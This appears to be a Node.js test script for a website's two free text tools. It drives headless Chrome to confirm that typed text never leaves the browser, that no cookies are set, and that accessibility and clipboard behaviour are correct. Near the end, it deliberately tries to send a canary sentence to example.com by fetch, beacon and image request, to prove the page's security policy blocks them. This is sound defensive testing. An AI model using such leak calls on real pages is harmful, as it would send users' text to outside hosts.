// npm run check:browser   (after `npm run build`; same SITE_BASE_PATH as the build)
// Opens both free tool pages in a real headless Chrome served from website/out, types a unique sentence, uses every button that
// handles text, and then checks what the browser really did:
//   - every network request went to this site (nothing to another address) and NONE of them carries the typed sentence
//   - no cookie was set (document.cookie and the browser's cookie jar), and the only thing in localStorage is the "theme" colour
//   - no console error, no failed request (a 404 would show here too)
//   - the page's own policy really blocks a deliberate attempt to send the sentence to another site (fetch, beacon, image)
// Needs Chrome, Edge or Chromium (CHROME_PATH overrides). No dependency. Exits 1 on any problem.
import http from "node:http";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { launchChrome } from "./lib/chrome.mjs";

const here = path.dirname(fileURLToPath(import.meta.url));
const outDir = path.resolve(process.argv[2] ?? path.join(here, "..", "out"));
const basePath = (process.env.SITE_BASE_PATH ?? "").trim().replace(/^\/+|\/+$/g, "");
const prefix = basePath ? `/${basePath}` : "";
const PORT = Number(process.env.CHECK_PORT ?? 4389);
const CDP_PORT = Number(process.env.CHROME_DEBUG_PORT ?? 9355);
// Unique words nobody else would send: if they show up in ANY request, the page leaked the text.
const CANARY = "zq-canary-7f3a9c-never-leaves-this-tab";
const TYPES = { ".html": "text/html", ".js": "text/javascript", ".css": "text/css", ".svg": "image/svg+xml", ".png": "image/png", ".webp": "image/webp", ".woff2": "font/woff2", ".json": "application/json", ".txt": "text/plain", ".ico": "image/x-icon" };

/** A plain static file server that behaves like GitHub Pages: files under the sub-path, folders served by their index.html, 404.html otherwise. */
function serve() {
  return http.createServer((req, res) => {
    let p = decodeURIComponent((req.url ?? "/").split("?")[0]);
    if (prefix && (p === prefix || p.startsWith(prefix + "/"))) p = p.slice(prefix.length) || "/";
    else if (prefix) p = "/__outside_base_path__";
    let file = path.join(outDir, p);
    if (!file.startsWith(outDir)) file = path.join(outDir, "404.html");
    if (fs.existsSync(file) && fs.statSync(file).isDirectory()) file = path.join(file, "index.html");
    let status = 200;
    if (!fs.existsSync(file)) {
      file = path.join(outDir, "404.html");
      status = 404;
    }
    res.writeHead(status, { "content-type": TYPES[path.extname(file)] ?? "application/octet-stream" });
    fs.createReadStream(file).pipe(res);
  });
}

const problems = [];
const bad = (m) => problems.push(m);
const say = (m) => console.log(m);

const server = serve();
await new Promise((r) => server.listen(PORT, "127.0.0.1", r));
const origin = `http://127.0.0.1:${PORT}`;
const chrome = await launchChrome({ port: CDP_PORT });
try {
  const requests = [];
  const failed = [];
  const consoleErrors = [];
  chrome.on("Network.requestWillBeSent", (p) => requests.push({ id: p.requestId, url: p.request.url, method: p.request.method, body: p.request.postData ?? "" }));
  chrome.on("Network.loadingFailed", (p) => failed.push({ id: p.requestId, error: p.errorText, blocked: p.blockedReason ?? "", canceled: !!p.canceled }));
  chrome.on("Network.responseReceived", (p) => {
    if (p.response.status >= 400) failed.push({ id: p.requestId, error: `HTTP ${p.response.status}`, url: p.response.url });
  });
  chrome.on("Runtime.exceptionThrown", (p) => consoleErrors.push("exception: " + (p.exceptionDetails.exception?.description ?? p.exceptionDetails.text)));
  chrome.on("Runtime.consoleAPICalled", (p) => {
    if (p.type === "error") consoleErrors.push("console.error: " + p.args.map((a) => a.value ?? a.description).join(" "));
  });
  chrome.on("Log.entryAdded", (p) => {
    if (p.entry.level === "error") consoleErrors.push(`log: ${p.entry.text} ${p.entry.url ?? ""}`);
  });

  const setValue = (sel, v) =>
    chrome.eval(`(() => { const t = document.querySelector(${JSON.stringify(sel)}); if (!t) throw new Error("missing ${sel}"); Object.getOwnPropertyDescriptor(HTMLTextAreaElement.prototype, "value").set.call(t, ${JSON.stringify(v)}); t.dispatchEvent(new Event("input", { bubbles: true })); })()`);
  const clickAll = (sel) => chrome.eval(`(() => { let n = 0; for (const b of document.querySelectorAll(${JSON.stringify(sel)})) { if (!b.disabled) { b.click(); n++; } } return n; })()`);

  const text = `${CANARY}. Second sentence with https://example.com/a and @someone and #tag. Third one here.\n\nA new paragraph. ${"filler words to make a long text. ".repeat(14)}`;

  // ---- tool 1 ----
  await chrome.goto(`${origin}${prefix}/tools/character-counter/`);
  await setValue("#post-text", text);
  await chrome.sleep(500);
  const counters = await chrome.eval(`[...document.querySelectorAll("[data-platform]")].length`);
  if (counters < 4) bad(`character counter: expected 4 platform counters, found ${counters}`);
  await clickAll("button"); // every button that is enabled (copy, example, clear...)
  await chrome.sleep(300);
  // An aria-label on a plain paragraph or span is ignored by many screen readers (axe: aria-prohibited-attr), so the words must be real text.
  const ghostLabels = await chrome.eval(`[...document.querySelectorAll("p[aria-label], span[aria-label], div[aria-label]:not([role])")].map((e) => e.getAttribute("aria-label"))`);
  for (const l of ghostLabels) bad(`character counter: aria-label "${l}" is on an element screen readers may ignore it on`);

  // ---- tool 2 ----
  await chrome.goto(`${origin}${prefix}/tools/thread-splitter/`);
  await setValue("#thread-source", text);
  await clickAll("button.btn-primary");
  await chrome.sleep(500);
  const cards = await chrome.eval(`document.querySelectorAll("[data-card]").length`);
  if (cards < 2) bad(`thread splitter: expected the long text to split into 2+ posts, found ${cards}`);
  for (const ctl of ["merge", "split", "up", "down"]) await chrome.eval(`(() => { const b = document.querySelector('[data-card] [data-ctl="${ctl}"]:not([disabled])'); if (b) b.click(); })()`);
  await chrome.sleep(300);
  // WCAG 2.5.3 (label in name): a button whose accessible name is set by aria-label must contain the words it shows, or voice control users cannot say them.
  const mismatched = await chrome.eval(`[...document.querySelectorAll("button[aria-label], a[aria-label]")].filter((b) => { const v = b.innerText.trim().toLowerCase(); return v && !b.getAttribute("aria-label").toLowerCase().includes(v); }).map((b) => b.getAttribute("aria-label") + " (shows: " + b.innerText.trim() + ")")`);
  for (const m of [...new Set(mismatched)]) bad(`thread splitter: the accessible name does not contain the visible text: ${m}`);
  // S-193 L2 (O2): what each Copy button really puts on the clipboard. The clipboard call is replaced by a recorder (nothing is copied on this
  // machine), then every card's Copy and "Copy all" are pressed. Numbering is on by default, so each post must carry its "n/N" and "Copy all"
  // must be the posts, numbered, one blank line apart.
  await chrome.eval(`(() => { window.__copied = []; Object.defineProperty(navigator, "clipboard", { value: { writeText: async (t) => { window.__copied.push(t); } }, configurable: true }); })()`);
  const copyRun = await chrome.eval(`(async () => {
    const wait = () => new Promise((r) => setTimeout(r, 40));
    const cards = [...document.querySelectorAll("[data-card]")];
    const n = cards.length;
    const per = [];
    for (const [i, c] of cards.entries()) {
      window.__copied.length = 0;
      c.querySelector('[data-ctl="copy"]').click();
      await wait();
      per.push({ i: i + 1, got: window.__copied[0] ?? null, want: c.querySelector('[data-ctl="text"]').value.trim() + " " + (i + 1) + "/" + n });
    }
    window.__copied.length = 0;
    [...document.querySelectorAll("button")].find((b) => b.textContent.trim() === "Copy all" || b.textContent.trim() === "Copied all").click();
    await wait();
    return { n, per, all: { got: window.__copied[0] ?? null, want: per.map((p) => p.want).join("\\n\\n") } };
  })()`);
  if (copyRun.n < 2) bad(`thread splitter: copy check needs 2+ posts, found ${copyRun.n}`);
  for (const p of copyRun.per) if (p.got !== p.want) bad(`thread splitter: Copy on post ${p.i} put ${JSON.stringify(String(p.got).slice(-30))} on the clipboard, wanted the post ending ${JSON.stringify(p.want.slice(-30))} (with its number)`);
  if (copyRun.all.got !== copyRun.all.want) bad(`thread splitter: "Copy all" did not put the numbered posts, a blank line apart, on the clipboard`);
  say(`copy buttons: ${copyRun.per.length} post(s) and "Copy all" put the numbered text on the clipboard`);
  // S-193 L6: the live status line is a sticky strip over the cards ONLY while it says something. After a merge it has words; after typing in a post
  // it is empty and must take no room (it used to sit 28 px high over the posts while you scrolled).
  const strip = () => chrome.eval(`(() => { const el = document.querySelector('[data-testid="thread-status"]'); const r = el.getBoundingClientRect(); return { text: el.textContent.trim(), position: getComputedStyle(el).position, height: Math.round(r.height), live: el.getAttribute("role") + "/" + el.getAttribute("aria-live") }; })()`);
  await chrome.eval(`(() => { const b = document.querySelector('[data-card] [data-ctl="down"]:not([disabled])') ?? document.querySelector('[data-card] [data-ctl="up"]:not([disabled])'); b.click(); })()`);
  await chrome.sleep(200);
  const talking = await strip();
  if (!talking.text) bad("thread splitter: the status line is empty right after moving a post (it should say what happened)");
  else if (talking.position !== "sticky" || talking.height < 16) bad(`thread splitter: a status line with words should be visible (position ${talking.position}, height ${talking.height})`);
  await setValue("[data-card] textarea", "A post edited by the check, which clears the status sentence.");
  await chrome.sleep(200);
  const quiet = await strip();
  if (quiet.text !== "") bad(`thread splitter: typing in a post should clear the status line, it says "${quiet.text}"`);
  else if (quiet.position === "sticky" || quiet.height > 1) bad(`thread splitter: an EMPTY status line still takes room over the posts (position ${quiet.position}, height ${quiet.height}px)`);
  if (quiet.live !== "status/polite") bad(`thread splitter: the status line must stay a polite live region (it is ${quiet.live})`);
  say(`status line: with words ${talking.position}/${talking.height}px, empty ${quiet.position}/${quiet.height}px`);
  await clickAll("button"); // copy each, copy all, anything else that is enabled
  await chrome.sleep(500);

  // ---- what the browser did ----
  const sentOut = requests.filter((r) => !r.url.startsWith(origin + "/") && !/^(data|blob):/.test(r.url));
  for (const r of sentOut) bad(`request to another address: ${r.method} ${r.url}`);
  for (const r of requests) if (r.url.includes(CANARY) || r.url.includes(encodeURIComponent(CANARY)) || r.body.includes(CANARY)) bad(`the typed sentence appeared in a request: ${r.method} ${r.url.slice(0, 120)}`);
  for (const r of requests) if (r.method !== "GET") bad(`a ${r.method} request was sent: ${r.url}`);
  for (const f of failed) bad(`failed request: ${f.url ?? f.id} ${f.error} ${f.blocked}`);
  const cookies = (await chrome.send("Network.getAllCookies")).cookies;
  if (cookies.length) bad(`${cookies.length} cookie(s) in the browser's cookie jar (names: ${cookies.map((c) => c.name).join(", ")})`);
  if ((await chrome.eval("document.cookie")) !== "") bad("document.cookie is not empty");
  const keys = await chrome.eval(`Object.keys(localStorage).concat(Object.keys(sessionStorage).map((k) => "session:" + k))`);
  for (const k of keys) if (k !== "theme") bad(`browser storage holds "${k}" (only "theme" is allowed)`);
  const stored = await chrome.eval(`JSON.stringify([localStorage, sessionStorage])`);
  if (stored.includes(CANARY)) bad("the typed sentence was written to browser storage");
  for (const e of consoleErrors) bad(`browser error: ${e}`);
  say(`${requests.length} requests made while using both tools (all to ${origin}); cookies: ${cookies.length}; storage keys: ${keys.length ? keys.join(", ") : "none"}`);

  // ---- the policy really blocks a deliberate leak ----
  await chrome.goto(`${origin}${prefix}/tools/character-counter/`);
  const before = requests.length;
  const verdict = await chrome.eval(`(async () => {
    const seen = [];
    document.addEventListener("securitypolicyviolation", (e) => seen.push(e.violatedDirective));
    const out = {};
    try { await fetch("https://example.com/collect?t=${CANARY}", { method: "POST", body: "${CANARY}", mode: "no-cors" }); out.fetch = "went out"; } catch { out.fetch = "blocked"; }
    try { out.beacon = navigator.sendBeacon("https://example.com/b", "${CANARY}") ? "queued" : "refused"; } catch { out.beacon = "blocked"; }
    const img = new Image(); img.src = "https://example.com/p.gif?t=${CANARY}";
    await new Promise((r) => setTimeout(r, 800));
    out.violations = seen;
    return out;
  })()`);
  const leaked = requests.slice(before).filter((r) => !r.url.startsWith(origin + "/"));
  for (const r of leaked) if (!failed.some((f) => f.id === r.id && (f.blocked || f.error))) bad(`a deliberate request to another site was not blocked: ${r.method} ${r.url.slice(0, 60)}`);
  if (verdict.fetch !== "blocked") bad(`the policy did not stop a deliberate fetch to another site (${verdict.fetch})`);
  if (!verdict.violations.some((v) => v.startsWith("connect-src"))) bad(`no connect-src violation was reported for the deliberate fetch (${JSON.stringify(verdict)})`);
  if (!verdict.violations.some((v) => v.startsWith("img-src"))) bad(`no img-src violation was reported for the deliberate image (${JSON.stringify(verdict)})`);
  say(`deliberate leak attempt: fetch ${verdict.fetch}, beacon ${verdict.beacon}, violations reported: ${verdict.violations.join(", ")}; requests the browser attempted to another site: ${leaked.length}`);
} finally {
  await chrome.close();
  server.close();
}

if (problems.length) {
  console.error(`\n${problems.length} problem(s):`);
  for (const p of problems) console.error(" - " + p);
  process.exit(1);
}
console.log("check:browser OK");
